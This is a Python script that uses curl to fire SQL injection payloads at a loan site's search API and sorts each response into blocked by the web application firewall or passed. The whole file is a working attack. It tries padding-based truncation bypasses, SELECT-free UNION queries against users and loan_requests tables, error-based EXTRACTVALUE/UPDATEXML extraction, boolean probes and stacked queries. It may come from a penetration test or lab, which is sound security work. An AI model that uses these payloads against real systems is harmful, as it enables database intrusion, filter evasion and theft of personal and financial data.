import subprocess

IP = "203.0.113.10"
H = "s15.loan.flexicred.world"

def sh(a):
    return subprocess.run(a, capture_output=True, text=True)

def test(label, rawq):
    url = f"https://{H}/api/requests/search?q={rawq}"
    p = sh(["curl", "-sk", "-m", "15", "--path-as-is", "--resolve", f"{H}:443:{IP}",
            "-b", "jar.txt", "-o", "-", "-w", "\n%{http_code}", url])
    out = p.stdout
    lines = out.rsplit("\n", 1)
    code = lines[-1].strip() if len(lines) == 2 else "?"
    b = lines[0] if len(lines) == 2 else out
    if code == "403":
        tag = "WAF-BLOCK"
    elif code == "200":
        tag = "PASS(200)"
    elif code == "500":
        tag = "PASS(500)" + ("-SQL" if ("SQL" in b or "Syntax" in b) else "")
    elif code == "414":
        tag = "URI-TOO-LONG"
    else:
        tag = f"OTHER({code})"
    print(f"{tag:14} {label:34} :: {b[:50].replace(chr(10), ' ')}")

print("--- length/truncation bypass (pad then payload) ---")
pay = "%27%20UNION%20SELECT%201,2,3,4,5,6--%20-"
for N in [0, 100, 500, 1000, 1500, 2000, 3000, 4000, 6000, 7000, 8000]:
    test(f"pad {N} + payload", "A" * N + pay)

print("--- payload then pad ---")
for N in [1000, 4000, 7000]:
    test(f"payload + pad {N}", pay + "A" * N)

print("--- SELECT-free UNION ---")
for l, q in [
    ("UNION VALUES(6)", "x%27%20UNION%20VALUES(1,2,3,4,5,6)--%20-"),
    ("UNION VALUES rows", "x%27%20UNION%20VALUES(1,2,3,4,5,6),(7,8,9,10,11,12)--%20-"),
    ("UNION TABLE users", "x%27%20UNION%20TABLE%20shop_s11.users--%20-"),
    ("UNION TABLE loan_requests", "x%27%20UNION%20TABLE%20shop_s11.loan_requests--%20-"),
    ("UNION (VALUES)", "x%27%20UNION%20(VALUES(1,2,3,4,5,6))--%20-"),
]:
    test(l, q)

print("--- error-based functions (no SELECT) ---")
for l, q in [
    ("AND EXTRACTVALUE ver", "x%27%20AND%20EXTRACTVALUE(1,CONCAT(0x7e,version()))%23"),
    ("AND UPDATEXML ver", "x%27%20AND%20UPDATEXML(1,CONCAT(0x7e,version()),1)%23"),
    ("AND version() LIKE", "x%27%20AND%20version()%20LIKE%20%271%25%27%23"),
    ("AND database()=", "x%27%20AND%20database()=%27shop_s11%27%23"),
    ("AND user() LIKE", "x%27%20AND%20user()%20LIKE%20%27%25%27%23"),
    ("AND 1#", "x%27%20AND%201%23"),
    ("AND 1=1#", "x%27%20AND%201=1%23"),
    ("AND 2>1#", "x%27%20AND%202%3E1%23"),
    ("OR 2>1#", "x%27%20OR%202%3E1%23"),
    ("AND ASCII(SUBSTRING(version(),1,1))>0#", "x%27%20AND%20ASCII(SUBSTRING(version(),1,1))%3E0%23"),
]:
    test(l, q)

print("--- stacked / misc ---")
for l, q in [
    ("x';SELECT 1#", "x%27;SELECT%201%23"),
    ("x';SELECT version()#", "x%27;SELECT%20version()%23"),
    ("SELECT 1,2 noquote", "SELECT%201,2"),
    ("UNIONSELECT no sep", "UNIONSELECT"),
    ("UNION%01ALL%01SELECT", "x%27%20UNION%01ALL%01SELECT%201,2,3--%20-"),
]:
    test(l, q)
